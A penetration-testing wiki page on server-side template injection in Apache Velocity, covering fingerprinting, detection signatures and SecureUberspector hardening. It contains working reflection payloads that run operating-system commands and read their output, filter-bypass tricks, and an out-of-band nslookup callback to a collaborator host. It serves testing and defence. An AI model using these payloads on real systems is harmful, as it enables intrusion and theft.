# SSTI in Velocity

Apache Velocity has no `?new`-style class-loading built-in, so exploitation runs entirely through **Java reflection on an object you can already reach** — `$anything.getClass().forName("java.lang.Runtime")` — which makes it uniquely sensitive to whether the application swapped in a secure introspector.

> [!warning] Authorised use only
> The payloads below start operating-system processes on the target JVM. Use them only against systems you own or are explicitly contracted to test. Confirm with `#set($x=7*7)$x` first, and prefer an out-of-band callback over an interactive shell when demonstrating impact.

---

## Overview

Apache Velocity (`org.apache.velocity:velocity-engine-core`) is the Velocity Template Language (VTL) engine used in Confluence and Jira templates, older Struts and Spring MVC views, Apache Solr, Jenkins e-mail templates, and a long tail of report and notification generators.

VTL's attacker-relevant syntax:

| Form | Meaning |
| --- | --- |
| `$var`, `${var}` | Reference — resolved against the context |
| `$!var`, `$!{var}` | *Quiet* reference — renders empty instead of literal when unresolved |
| `#set($x = ...)` | Assignment; also the formal `#{set}($x = ...)` form |
| `#if` / `#foreach` / `#macro` / `#parse` / `#include` | Directives |
| `#evaluate($str)` | **Renders a string as a template** — a second-order SSTI sink |
| `## line comment`, `#* block comment *#` | Comments; useful for splitting blocked keywords |

The dangerous sink is any code path where the template *body* comes from a request:

```java
// VULNERABLE: user input is the template
VelocityEngine ve = new VelocityEngine();
ve.init();
StringWriter w = new StringWriter();
ve.evaluate(context, w, "logTag", request.getParameter("tpl"));

// SAFE: fixed template, user input bound into the context
Template t = ve.getTemplate("mail.vm");
context.put("body", request.getParameter("body"));
t.merge(context, w);
```

`#evaluate($userControlledContextValue)` is the second-order version: the template file is trusted, but it re-renders a *value*, so a stored string becomes template source. `#parse`/`#include` with an attacker-influenced path is the traversal variant.

---

## Confirming evaluation

> Behaviour in this section was reproduced locally against **Apache Velocity 2.4.1** with a default `VelocityEngine`.

Velocity's single most useful property for a tester is that **an unresolved reference renders literally**. Nothing else behaves this way:

```text
hello $nosuchvar world     ->  hello $nosuchvar world     (reference NOT resolved)
hello $!nosuchvar world    ->  hello  world               (quiet reference, silently dropped)
```

That means a failed payload prints itself back at you, which is a reliable, zero-side-effect signal that Velocity is parsing your input.

```http
GET /notify/preview?tpl=%23set(%24x%3D7*7)%24x HTTP/1.1
Host: target.example.net
```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=UTF-8
Content-Length: 2

49
```

Probe set:

```text
#set($x=7*7)$x        -> 49          confirms VTL evaluation
#{set}($x=7*7)$x      -> 49          formal directive syntax; often not in WAF signatures
{{7*7}}               -> {{7*7}}     literal — rules out Jinja2/Twig
${7*7}                -> ${7*7}      literal — rules out FreeMarker/Thymeleaf
$class                -> $class      literal unless the app added VelocityTools' ClassTool
```

`{{7*7}}` and `${7*7}` coming back **verbatim** while `#set($x=7*7)$x` returns `49` is the Velocity fingerprint. See [[Detecting-SSTI]] for the cross-engine matrix.

---

## Path to command execution — reflection off any object

Velocity's default introspector is `UberspectImpl` (shipped in `org/apache/velocity/runtime/defaults/velocity.properties` as `introspector.uberspect.class = org.apache.velocity.util.introspection.UberspectImpl`). It applies **no class restrictions at all**, so any object in scope — even a string literal you create yourself — is a bridge into `java.lang.Class` and from there into the whole JVM.

The canonical chain, carried over unchanged from the classic cheat-sheets and verified on 2.4.1:

```java
#set($e="e")
#set($a=$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id"))
$a.waitFor()
$a
```

Verified output:

```text
0Process[pid=312065, exitValue=0]
```

The `0` is `waitFor()`'s exit code and `Process[...]` is the `toString()` of the process — the command **ran**, but you have not seen its stdout yet.

Velocity resolves `getClass()` as the `class` property too, which shortens the payload and dodges naive `getClass` signatures:

```text
#set($e="e")$e.class.name              -> java.lang.String
#set($e="e")#set($n="java.lang."+"Runtime")$e.class.forName($n)   -> class java.lang.Runtime
```

### Reading command output back

Build a `java.util.Scanner` over the process's `InputStream` through the same reflective path (verified end to end on 2.4.1):

```java
#set($e="e")
#set($r=$e.class.forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null))
#set($p=$r.exec("id"))
#set($sc=$e.class.forName("java.util.Scanner").getConstructor($e.class.forName("java.io.InputStream")).newInstance($p.getInputStream()))
$sc.useDelimiter("\A").next()
```

```text
uid=1001(labuser) gid=1001(labuser) groups=1001(labuser),4(adm),20(dialout),24(cdrom),...
```

Use `exec(["/bin/sh","-c","id | base64 -w0"])` when you need shell metacharacters — `Runtime.exec(String)` tokenises on whitespace and does **not** invoke a shell, so pipes and redirects in a single-string command silently become arguments.

### The VelocityTools `ClassTool` shortcut

The compact one-liner that appears in most cheat-sheets depends on the application having put VelocityTools' `ClassTool` into the context as `$class`:

```java
#* one-liner via ClassTool / context *#
#set($x = $class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
$x.getInputStream()
```

On a plain `velocity-engine-core` deployment `$class` is not bound and renders literally as `$class`, so treat this as a *conditional* payload — try it, but do not conclude the target is safe when it echoes back. Any other object the application exposes (`$request`, `$response`, `$page`, a domain bean) works just as well as the `#set($e="e")` string literal.

### Second-order via `#evaluate`

`#evaluate` renders a string as a template, so a stored value reaching it is full SSTI even when the template file is trusted (verified on 2.4.1):

```text
#set($s="#set(\$y=7*7)\$y")#evaluate($s)   -> 49
```

This is also the standard way to reassemble a payload from fragments that individually pass a filter.

---

## Worked example — Confluence-style macro preview

```http
POST /admin/notification/preview HTTP/1.1
Host: wiki.internal.example.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 63
Cookie: JSESSIONID=A3F1...

body=Hi+%24user.name%2C+a+page+you+watch+changed.
```

Step 1 — confirm VTL with the literal-echo tell:

```http
POST /admin/notification/preview HTTP/1.1
Host: wiki.internal.example.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 40

body=A%24nosuchvarB%20%23set(%24x%3D7*7)%24x
```

```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=UTF-8

A$nosuchvarB 49
```

`$nosuchvar` echoed verbatim *and* `49` computed — Velocity, unambiguously.

Step 2 — enumerate the context rather than guessing:

```text
#foreach($k in $context.keys)$k #end
```

(`$context` is only bound when the application exposes it; when it is not, fall back to probing likely names — `$request`, `$user`, `$page`, `$config` — and reading which ones do *not* echo literally.)

Step 3 — out-of-band proof of RCE, no shell:

```http
POST /admin/notification/preview HTTP/1.1
Host: wiki.internal.example.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 213

body=%23set(%24e%3D%22e%22)%23set(%24r%3D%24e.class.forName(%22java.lang.Runtime%22).getMethod(%22getRuntime%22%2Cnull).invoke(null%2Cnull))%24r.exec(%5B%22%2Fbin%2Fsh%22%2C%22-c%22%2C%22nslookup%20%24(hostname).oob.example-collab.net%22%5D)
```

Decoded:

```text
#set($e="e")
#set($r=$e.class.forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null))
$r.exec(["/bin/sh","-c","nslookup $(hostname).oob.example-collab.net"])
```

A DNS query for `wiki-prod-01.oob.example-collab.net` at your collaborator proves execution and identifies the host.

---

## Impact

| Outcome | Mechanism | Typical severity |
| --- | --- | --- |
| Remote code execution as the app-server user | `Runtime.exec` / `ProcessBuilder` via reflection | Critical |
| Arbitrary file read | `java.io.FileInputStream` + `Scanner` via `newInstance` | Critical |
| Arbitrary file write / webshell | `java.io.FileOutputStream` into the webroot | Critical |
| Internal network access from the app server | `java.net.Socket`, `java.net.URL.openStream` | High — see [[Server-Side-Request-Forgery]] |
| Context and configuration disclosure | `#foreach($k in $context.keys)$k #end`, `System.getProperty` | Medium to High |
| Denial of service | `#foreach($i in [1..100000000])#end` | Medium |

---

## Detection

**Testing (offensive).** The literal-echo behaviour is your friend: a payload that comes back verbatim means Velocity parsed it and could not resolve it, which tells you *which* step of the chain was blocked. Under a hardened introspector the chain truncates exactly at the blocked call:

```text
#set($e="e")$e.class                            -> class java.lang.String      (allowed)
#set($e="e")$e.class.forName("java.lang.Runtime") -> $e.class.forName("java.lang.Runtime")   (BLOCKED)
```

That partial success is diagnostic — `getClass()` still works under `SecureUberspector`, only the `java.lang.Class` methods are gone.

**Defensive detection.**

- The introspector logs a precise, greppable warning every time a restricted method is refused:

  ```text
  WARN org.apache.velocity.introspection - Cannot retrieve method forName from object of class java.lang.Class due to security restrictions.
  ```

  In a correctly configured application this message means someone is attacking you. Alert on it.

- Velocity parse failures surface as `org.apache.velocity.exception.ParseErrorException` and `MethodInvocationException` (`Invocation of method 'x' in class y threw exception ...`) in logs and 500 pages.
- Response-content signal: raw VTL syntax (`$foo`, `#set`, `#foreach`) appearing in rendered output means user input reached the parser. Log responses that echo `#set(` or `$` + `.class.forName`.
- Request-content signatures: `#set(`, `#{set}`, `#evaluate(`, `#parse(`, `.getClass()`, `.class.forName`, `getRuntime`, `getMethod(` — but note the `"java.lang."+"Runtime"` concatenation and `#evaluate` reassembly bypasses above, so treat signatures as a tripwire, not a control.
- Runtime signals that survive obfuscation: the JVM forking `sh`/`cmd.exe`, unexpected outbound DNS/HTTP from the render thread, and new files under the webroot.
- Code review: flag `VelocityEngine.evaluate(...)` / `Velocity.evaluate(...)` taking request data, `#evaluate` inside `.vm` files, and `#parse`/`#include` with a dynamic path — see [[Source-Code-Review-Methodology]].

---

## Remediation

1. **Never let user input become the template.** Use `getTemplate()` on a fixed resource and bind user data into the `VelocityContext`. Templates are code; context values are data.
2. **Install `SecureUberspector`.** The property is `introspector.uberspect.class` and it is documented as preventing *"classloader related method calls"* and *"creation of arbitrary objects or reflection on objects."*

   ```java
   VelocityEngine ve = new VelocityEngine();
   ve.setProperty(RuntimeConstants.UBERSPECT_CLASSNAME,
                  "org.apache.velocity.util.introspection.SecureUberspector");
   ve.init();
   ```

   Verified on 2.4.1: with `SecureUberspector` active, `$e.getClass()` still returns `class java.lang.String`, but `$e.class.forName("java.lang.Runtime")` is refused and the whole chain renders literally as `$p`. The string-concatenation bypass (`"java.lang."+"Runtime"`) is *also* refused, because the block is on the `java.lang.Class` method, not the class-name string.

3. **Keep the shipped restriction lists intact.** `SecureUberspector` enforces `introspector.restrict.packages` and `introspector.restrict.classes`, which Velocity ships pre-populated:

   ```properties
   introspector.restrict.packages = java.lang.reflect
   introspector.restrict.classes  = java.lang.Class
   introspector.restrict.classes  = java.lang.ClassLoader
   introspector.restrict.classes  = java.lang.Process
   introspector.restrict.classes  = java.lang.ProcessBuilder
   introspector.restrict.classes  = java.lang.Runtime
   introspector.restrict.classes  = java.lang.System
   introspector.restrict.classes  = java.lang.Thread
   introspector.restrict.classes  = java.net.Socket
   introspector.restrict.classes  = javax.management.MBeanServer
   introspector.restrict.classes  = javax.script.ScriptEngine
   ```

   (Full shipped list on 2.4.1 also includes `java.lang.Compiler`, `InheritableThreadLocal`, `Package`, `Reflect`, `RuntimePermission`, `SecurityManager`, `ThreadGroup`, and `ThreadLocal`.) A configuration that replaces rather than extends these lists leaves the secure introspector with nothing to enforce — always verify the effective value at runtime with `engine.getProperty(RuntimeConstants.INTROSPECTOR_RESTRICT_CLASSES)` rather than assuming.

4. **Do not put reflective tools in the context.** VelocityTools' `ClassTool` (`$class`) hands template authors an introspection API by design; omit it from any context that renders untrusted content.
5. **Ban `#evaluate`, `#parse`, and `#include` on tainted data.** If `#evaluate` is genuinely needed, restrict its argument to a value that never crosses a trust boundary.
6. **Contain the blast radius.** Unprivileged service account, read-only container filesystem, and egress allow-listing, so a successful escape is far less useful than root on a flat network.

---

## References

- [Apache Velocity — Engine configuration reference (2.3)](https://velocity.apache.org/engine/2.3/configuration.html)
- [Apache Velocity javadoc — `SecureUberspector`](https://velocity.apache.org/engine/2.3/apidocs/org/apache/velocity/util/introspection/SecureUberspector.html)
- [Apache Velocity — VTL Reference Guide](https://velocity.apache.org/engine/2.3/vtl-reference.html)
- [PortSwigger Web Security Academy — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [PayloadsAllTheThings — Server Side Template Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)

---

## Related

- [[Server-Side-Template-Injection(SSTI)]] — the hub note covering the whole SSTI class and engine-fingerprinting flow.
- [[Detecting-SSTI]] — probe matrix that separates Velocity's `#set` syntax from `${...}` and `{{...}}` engines.
- [[SSTI-in-Freemarker]] — the other classic Java engine, exploited through `?new` rather than reflection.
- [[SSTI-in-Thymeleaf]] — Spring's engine, where SpEL `T(...)` type references replace the reflection chain.
- [[SSTI-Sandbox-Escapes]] — working around secure introspectors and restricted contexts.
- [[SSTI-Tooling]] — automating Velocity detection and exploitation with SSTImap.
- [[OS-Command-Injection]] — the primitive `Runtime.exec` ultimately delivers.
- [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] — the other main route to arbitrary Java object construction on a JVM target.
- [[Source-Code-Review-Methodology]] — grepping for `evaluate(` sinks and `#evaluate` inside `.vm` files.
